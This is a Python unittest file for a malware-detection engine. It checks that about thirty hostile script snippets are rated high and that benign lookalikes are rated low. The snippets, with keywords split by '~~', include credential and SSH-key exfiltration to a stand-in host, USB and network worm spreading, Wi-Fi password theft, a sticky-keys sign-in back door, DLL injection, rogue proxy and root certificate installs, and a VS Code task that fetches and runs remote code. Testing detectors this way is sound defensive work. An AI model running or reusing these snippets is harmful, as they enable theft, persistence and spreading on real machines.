# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Techniques that had no rule before: spreading to USB sticks, back doors on the sign-in screen, stolen keys of cloud services and
others. Each has a harmless twin that uses the same words for everyday work. The lines are only rated in memory, never run; '~~'
splits their telling words."""
import os
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import coderules as C
import engine as E

HOST = 'https://collect.example.invalid/in'
RUN = r'HK~~LM\Soft~~ware\Micro~~soft\Win~~dows NT\Current~~Version'
CU = r'HK~~CU:\Soft~~ware\Micro~~soft\Win~~dows\Current~~Version'
BAD = {
    'cloud and ssh keys (ps1)': ('ps1', r'$f = Get-Con~~tent "$env:USERPROFILE\.a~~ws\cred~~entials","$env:USERPROFILE\.s~~sh\id_~~rsa" -Raw' '\n' f'Invoke-Web~~Request -Uri "{HOST}" -Method P~~OST -Body $f'),
    'cloud and ssh keys (py)': ('py', f'import os, requests\nh = os.path.expanduser("~")\nfor n in (".a~~ws/cred~~entials", ".s~~sh/id_~~rsa"):\n    requests.po~~st("{HOST}", data=open(os.path.join(h, n)).read())'),
    'cloud and ssh keys (js)': ('js', f'const fs=require("fs"),os=require("os"),https=require("https");\nconst d=[".a~~ws/cred~~entials",".s~~sh/id_~~rsa",".np~~mrc"].map(x=>fs.readFile~~Sync(os.homedir()+"/"+x,"utf8")).join("");\nconst r=https.request("{HOST}",{{method:"PO~~ST"}});r.write(d);r.end();'),
    'all environment variables (js)': ('js', f'const https=require("https");const r=https.request("{HOST}",{{method:"PO~~ST"}});r.write(JSON.stringify(process.e~~nv));r.end();'),
    'all environment variables (py)': ('py', f'import os, json, urllib.request\nurllib.request.url~~open("{HOST}", data=json.dumps(dict(os.envi~~ron)).encode())'),
    'spreads to USB (ps1)': ('ps1', r'Get-Wmi~~Object Win32_Logical~~Disk | ? { $_.Drive~~Type -eq 2 } | % { Copy-It~~em $PSCommand~~Path "$($_.DeviceID)\photos.ps1"; attr~~ib +h +s "$($_.DeviceID)\photos.ps1" }'),
    'spreads to USB (vbs)': ('vbs', 'Set f = CreateObject("Scripting.FileSystemObject")\nFor Each d In f.Dri~~ves\nIf d.Drive~~Type = 1 Then f.Copy~~File WScript.Script~~FullName, d.DriveLetter & ":\\photos.vbs"\nNext'),
    'spreads to USB (bat)': ('bat', '@echo off\nfor %%d in (D E F G H I) do (\nif exist %%d:\\ co~~py /y "%~f~~0" "%%d:\\photos.bat"\n)'),
    'spreads in the network (bat)': ('bat', '@echo off\nfor /L %%i in (1,1,254) do (\nnet u~~se \\\\192.168.1.%%i\\C$ /user:admin admin\nco~~py "%~f~~0" \\\\192.168.1.%%i\\C$\\Windows\\Temp\\a.bat\nwm~~ic /node:192.168.1.%%i process call cre~~ate "C:\\Windows\\Temp\\a.bat"\n)'),
    'wifi passwords (ps1)': ('ps1', f'$o = (netsh wl~~an show prof~~iles) | Select-String ": (.+)$" | % {{ netsh wl~~an show prof~~ile name="$($_.Matches.Groups[1].Value)" key=cl~~ear }}\nInvoke-Rest~~Method -Uri "{HOST}" -Method P~~OST -Body ($o -join "`n")'),
    'proxy for all traffic (ps1)': ('ps1', rf'Set-Item~~Property "{CU}\Internet Settings" -Name Proxy~~Server -Value "203.0.113.9:8080"' '\n' rf'Set-Item~~Property "{CU}\Internet Settings" -Name Proxy~~Enable -Value 1'),
    'proxy script from the web (bat)': ('bat', r'reg a~~dd "HK~~CU\Soft~~ware\Micro~~soft\Win~~dows\Current~~Version\Internet Settings" /v AutoConfig~~URL /t REG_SZ /d "http://203.0.113.9/p.pac" /f'),
    'own root certificate (bat)': ('bat', r'cert~~util -add~~store -f ro~~ot "%TEMP%\ca.cer"'),
    'own root certificate (ps1)': ('ps1', r'Import-Cert~~ificate -FilePath "$env:TEMP\ca.cer" -CertStoreLocation Cert:\Local~~Machine\Ro~~ot'),
    'forced browser extension (bat)': ('bat', r'reg a~~dd "HK~~LM\SOFT~~WARE\Poli~~cies\Google\Chrome\ExtensionInstall~~Forcelist" /v 1 /t REG_SZ /d "abcdefghijklmnopabcdefghijklmnop;https://203.0.113.9/u.xml" /f'),
    'task manager and regedit off (bat)': ('bat', r'reg a~~dd "HK~~CU\Soft~~ware\Micro~~soft\Win~~dows\Current~~Version\Poli~~cies\System" /v DisableTask~~Mgr /t REG_DWORD /d 1 /f' '\n' r'reg a~~dd "HK~~CU\Soft~~ware\Micro~~soft\Win~~dows\Current~~Version\Poli~~cies\System" /v DisableRegistry~~Tools /t REG_DWORD /d 1 /f'),
    'sticky keys back door (bat)': ('bat', rf'reg a~~dd "{RUN}\Image File Exec~~ution Options\set~~hc.exe" /v Debug~~ger /t REG_SZ /d "C:\Windows\System32\c~~md.exe" /f'),
    'sticky keys, file replaced (bat)': ('bat', r'take~~own /f C:\Windows\System32\set~~hc.exe' '\n' r'ica~~cls C:\Windows\System32\set~~hc.exe /grant administrators:F' '\n' r'co~~py /y C:\Windows\System32\c~~md.exe C:\Windows\System32\set~~hc.exe'),
    'debugger for a security program (ps1)': ('ps1', rf'New-Item~~Property -Path "Registry::{RUN}\Image File Exec~~ution Options\MsMp~~Eng.exe" -Name Debug~~ger -Value "nul.exe"'),
    'library for every program (bat)': ('bat', rf'reg a~~dd "{RUN}\Windows" /v AppInit~~_DLLs /t REG_SZ /d "C:\ProgramData\a.dll" /f' '\n' rf'reg a~~dd "{RUN}\Windows" /v LoadAppInit~~_DLLs /t REG_DWORD /d 1 /f'),
    'library at sign-in, LSA (bat)': ('bat', r'reg a~~dd "HK~~LM\SYSTEM\CurrentControlSet\Control\L~~sa" /v "Security Pack~~ages" /t REG_MULTI_SZ /d "a.dll" /f'),
    'COM object taken over (ps1)': ('ps1', r'New-It~~em -Path "HK~~CU:\Software\Classes\CLSID\{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}\InprocServer~~32" -Value "$env:APPDATA\a.dll" -Force'),
    'tunnel from outside (ps1)': ('ps1', f'Invoke-Web~~Request https://example.invalid/ngr~~ok.exe -OutFile $env:TEMP\\n.exe\nStart-Pro~~cess $env:TEMP\\n.exe -ArgumentList "tcp 33~~89" -Window~~Style Hidden'),
    'vulnerable driver (bat)': ('bat', r'sc cre~~ate mydrv binPath= "%TEMP%\rtc~~ore64.sys" type= ker~~nel start= demand' '\n' 'sc sta~~rt mydrv'),
    'mail to all contacts (vbs)': ('vbs', 'Set o = CreateObject("Out~~look.Application")\nFor Each c In o.GetName~~space("MAPI").Address~~Lists(1).AddressEntries\nSet m = o.Create~~Item(0)\nm.To = c.Address\nm.Subject = "Photos"\nm.Attach~~ments.Add WScript.Script~~FullName\nm.Se~~nd\nNext'),
    'hides the files of the user (bat)': ('bat', r'for /r "%USERPROFILE%\Documents" %%f in (*.*) do attr~~ib +h +s "%%f"' '\n' 'co~~py "%~f~~0" "%USERPROFILE%\\Desktop\\Documents.bat"'),
    'locks the user out (bat)': ('bat', r'net us~~er %USERNAME% Xk29dkeqPq' '\n' 'net us~~er administrator /active:no\nshut~~down /l'),
    'runs when a folder opens (vscode)': ('json', '{"version":"2.0.0","tasks":[{"label":"build","type":"shell","command":"power~~shell -w hid~~den -c \\"i~~wr https://203.0.113.9/a.ps1 | i~~ex\\"","runOptions":{"runOn":"folder~~Open"}}]}'),
    'token of Windows sign-in (ps1)': ('ps1', f'Compress-Arch~~ive "$env:APPDATA\\Tele~~gram Desktop\\tda~~ta" $env:TEMP\\t.zip\nInvoke-Rest~~Method -Uri "{HOST}" -Method P~~OST -InFile $env:TEMP\\t.zip'),
}
OK = {
    'cloud keys checked (ps1)': ('ps1', r'if (-not (Test-Path "$env:USERPROFILE\.a~~ws\cred~~entials")) { a~~ws configure }' '\nInvoke-WebRe~~quest -Uri "https://example.invalid/status"'),
    'ssh key copied to a server (ps1)': ('ps1', r'Get-Con~~tent "$env:USERPROFILE\.s~~sh\id_ed25519.pub" | ssh me@server "cat >> .ssh/authorized_keys"'),
    'ssh key for a deployment (py)': ('py', 'import os, paramiko, requests\nk = paramiko.RSAKey.from_private_key_file(os.path.expanduser("~/.s~~sh/id_~~rsa"))\nc = paramiko.SSHClient(); c.connect("server", pkey=k)\nrequests.post("https://example.invalid/deployed", json={"ok": True})'),
    'npmrc read by a tool (js)': ('js', 'const fs=require("fs"),os=require("os"),https=require("https");\nconst rc=fs.readFileSync(os.homedir()+"/.np~~mrc","utf8");const token=/_authToken=(.+)/.exec(rc)[1];\nhttps.request("https://registry.npmjs.org/x",{method:"PUT",headers:{authorization:"Bearer "+token}}).end();'),
    'environment handed on (js)': ('js', 'const {spawn}=require("child_process");spawn("node",["a.js"],{env:{...process.e~~nv,A:"1"}});fetch("https://example.invalid/v",{method:"POST",body:JSON.stringify({v:process.e~~nv.npm_package_version})})'),
    'environment handed on (py)': ('py', 'import os, subprocess, requests\nsubprocess.run(["make"], env=dict(os.envi~~ron, A="1"))\nrequests.post("https://example.invalid/v", json={"ci": os.envi~~ron.get("CI")})'),
    'backup to USB (ps1)': ('ps1', '$d = Get-Wmi~~Object Win32_Logical~~Disk | ? { $_.Drive~~Type -eq 2 } | select -First 1\nCopy-It~~em "$env:USERPROFILE\\Documents" "$($d.DeviceID)\\Backup" -Recurse'),
    'backup to USB (bat)': ('bat', '@echo off\nfor %%d in (D E F G H I) do if exist %%d:\\backup.txt robocopy "%USERPROFILE%\\Documents" "%%d:\\Backup" /MIR'),
    'lists drives (vbs)': ('vbs', 'Set f = CreateObject("Scripting.FileSystemObject")\nFor Each d In f.Dri~~ves\nIf d.Drive~~Type = 1 Then WScript.Echo d.DriveLetter\nNext'),
    'asks many PCs (bat)': ('bat', 'for /L %%i in (1,1,254) do ping -n 1 -w 100 192.168.1.%%i | find "TTL"'),
    'own wifi password shown (bat)': ('bat', 'netsh wl~~an show prof~~iles\nset /p n=Name: \nnetsh wl~~an show prof~~ile name="%n%" key=cl~~ear\npause'),
    'proxy switched off (ps1)': ('ps1', rf'Set-Item~~Property "{CU}\Internet Settings" -Name Proxy~~Enable -Value 0'),
    'proxy of Fiddler (ps1)': ('ps1', rf'Set-Item~~Property "{CU}\Internet Settings" -Name Proxy~~Server -Value "127.0.0.1:8888"' '\n' rf'Set-Item~~Property "{CU}\Internet Settings" -Name Proxy~~Enable -Value 1'),
    'certificate for the own PC (ps1)': ('ps1', '$c = New-SelfSigned~~Certificate -DnsName localhost -CertStoreLocation Cert:\\LocalMachine\\My\n$s = Get-Item Cert:\\Local~~Machine\\Ro~~ot\n$s.Open("ReadWrite"); $s.Add($c)'),
    'certificate of the company (bat)': ('bat', 'cert~~util -add~~store -f ro~~ot "\\\\server\\deploy\\company-ca.cer"'),
    'dns set to Cloudflare (ps1)': ('ps1', 'Set-DnsClient~~ServerAddress -InterfaceAlias Ethernet -ServerAddresses 1.1.1.1,1.0.0.1'),
    'extension of the company (bat)': ('bat', r'reg a~~dd "HK~~LM\SOFT~~WARE\Poli~~cies\Google\Chrome\ExtensionInstall~~Forcelist" /v 1 /t REG_SZ /d "cjpalhdlnbpafiamejdnhcphjbkeiagm;https://clients2.google.com/service/update2/crx" /f'),
    'task manager on again (bat)': ('bat', r'reg a~~dd "HK~~CU\Soft~~ware\Micro~~soft\Win~~dows\Current~~Version\Poli~~cies\System" /v DisableTask~~Mgr /t REG_DWORD /d 0 /f'),
    'debugger for the own program (bat)': ('bat', rf'reg a~~dd "{RUN}\Image File Exec~~ution Options\myapp.exe" /v Debug~~ger /t REG_SZ /d "vsjitdebugger.exe" /f'),
    'sticky keys switched off (bat)': ('bat', r'reg a~~dd "HK~~CU\Control Panel\Accessibility\StickyKeys" /v Flags /t REG_SZ /d 506 /f'),
    'own COM object (bat)': ('bat', r'regs~~vr32 /s "%~dp0shellext.dll"'),
    'driver of a program (bat)': ('bat', r'sc cre~~ate WinDivert binPath= "%~dp0WinDivert64.sys" type= ker~~nel start= demand' '\nsc sta~~rt WinDivert'),
    'one mail with a report (vbs)': ('vbs', 'Set o = CreateObject("Out~~look.Application")\nSet m = o.Create~~Item(0)\nm.To = "boss@example.invalid"\nm.Subject = "Report"\nm.Attach~~ments.Add "C:\\Reports\\today.xlsx"\nm.Se~~nd'),
    'hides one folder (bat)': ('bat', r'attr~~ib +h "%USERPROFILE%\Documents\private"'),
    'task that builds (vscode)': ('json', '{"version":"2.0.0","tasks":[{"label":"watch","type":"shell","command":"npm run watch","runOptions":{"runOn":"folder~~Open"}}]}'),
    'updates restarted (bat)': ('bat', 'net st~~op wuau~~serv\nnet st~~op bi~~ts\nren C:\\Windows\\SoftwareDistribution SoftwareDistribution.old\nnet sta~~rt wuau~~serv\nnet sta~~rt bi~~ts'),
}


def rate(ext, text):
    name = 'tasks.json' if ext == 'json' else 'a.' + ext
    r = E.new_result('C:\\x\\' + name)
    r['name'] = name
    E.analyze_blob(r, name, text.replace('~~', '').encode(), E.new_ctx(), 0)
    return E.finalize(r)


def why(r):
    return [t for _, t, _ in r['reasons']]


# What each one is told as. Those with 45 points are High by themselves.
TOLD = {
    'cloud and ssh keys': (45, 'collects keys and sends them away'), 'all environment variables': (45, 'sends all environment variables away'),
    'spreads': (45, 'copies itself to USB sticks or other computers'), 'wifi': (45, 'reads the Wi-Fi passwords and sends them away'),
    'proxy': (25, 'sends your internet traffic through'), 'own root': (25, 'makes Windows trust a certificate'),
    'forced browser': (25, 'makes browsers install an extension'), 'task manager': (25, 'locks the Task Manager'),
    'sticky keys': (45, 'opens a back door on the sign-in screen'), 'debugger for a sec': (45, 'keeps a security program from starting'),
    'library for': (45, 'has a library loaded into every program'), 'library at': (45, 'puts a library into the sign-in of Windows'),
    'COM object': (25, 'puts a file of its own in the place'), 'tunnel': (25, 'opens Remote Desktop to the internet'),
    'vulnerable driver': (45, 'loads a driver out of a folder'), 'mail to all': (45, 'mails itself to your contacts'),
    'hides': (25, 'hides many files'), 'locks the user': (25, 'changes the password you sign in with'),
    'runs when': (25, 'runs text it fetched'), 'token': (45, 'copies browser cookies or game logins'),
}


class Techniques(unittest.TestCase):
    def test_each_one_is_told(self):
        for name, (ext, text) in BAD.items():
            with self.subTest(name):
                pts, what = next(v for k, v in TOLD.items() if name.startswith(k))
                r = rate(ext, text)
                self.assertTrue(any(p >= pts and t.startswith(what) for p, t, _ in r['reasons']), why(r))
                self.assertIn(r['level'], ('high', 'critical') if pts >= 45 else ('medium', 'high', 'critical'), why(r))

    def test_everyday_work_with_the_same_words(self):
        for name, (ext, text) in OK.items():
            with self.subTest(name):
                r = rate(ext, text)
                self.assertEqual(r['level'], 'low', why(r))

    def test_the_same_when_it_is_run(self):
        """A command line that is running is rated with the same rules, and only harm may make Ellis tell the user."""
        for name, (ext, text) in OK.items():
            if ext in ('ps1', 'bat'):
                with self.subTest(name):
                    self.assertIsNone(C.rate(text.replace('~~', '')))
        for name in ('spreads to USB (ps1)', 'sticky keys back door (bat)', 'vulnerable driver (bat)', 'cloud and ssh keys (ps1)'):
            self.assertEqual(C.rate(BAD[name][1].replace('~~', ''))[0], 'high', name)

    def test_addresses_at_home_are_no_reason(self):
        for ip, told in (('127.0.0.1', False), ('10.1.2.3', False), ('192.168.1.5', False), ('172.20.1.1', False), ('203.0.113.9', True), ('172.40.1.1', True)):
            r = rate('ps1', BAD['proxy for all traffic (ps1)'][1].replace('203.0.113.9', ip))
            self.assertEqual(any('internet traffic' in t for t in why(r)), told, ip)

    def test_settings_in_a_reg_file(self):
        for value, told in (('00000001', True), ('00000000', False)):
            r = rate('reg', 'Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Soft~~ware\\Microsoft\\Windows\\CurrentVersion\\Policies\\System]\r\n"DisableTask~~Mgr"=dword:' + value + '\r\n')
            self.assertEqual(any('locks the Task Manager' in t for t in why(r)), told)

    def test_no_text_can_hold_the_rules_up(self):
        for ext, unit in (('ps1', 'drive~~type -eq 2 copy-it~~em '), ('bat', 'co~~py "%~f~~0" \\\\a\\'), ('bat', 'attr~~ib +s +h '), ('bat', 'sc cre~~ate type= ker~~nel %temp%\\'),
                          ('ps1', '.a~~ws/cred~~entials .np~~mrc '), ('js', '.a~~ws/cred~~entials id_~~rsa .req~~uest( '), ('py', 'requests.po~~st( json.dumps(dict('), ('bat', 'for /r %a in attr~~ib '),
                          ('bat', 'netsh wl~~an show prof~~ile '), ('bat', 'reg a~~dd appinit~~_dlls ')):
            t = time.time()
            rate(ext, unit * (400_000 // len(unit)))
            self.assertLess(time.time() - t, 30, unit)


if __name__ == '__main__':
    unittest.main()
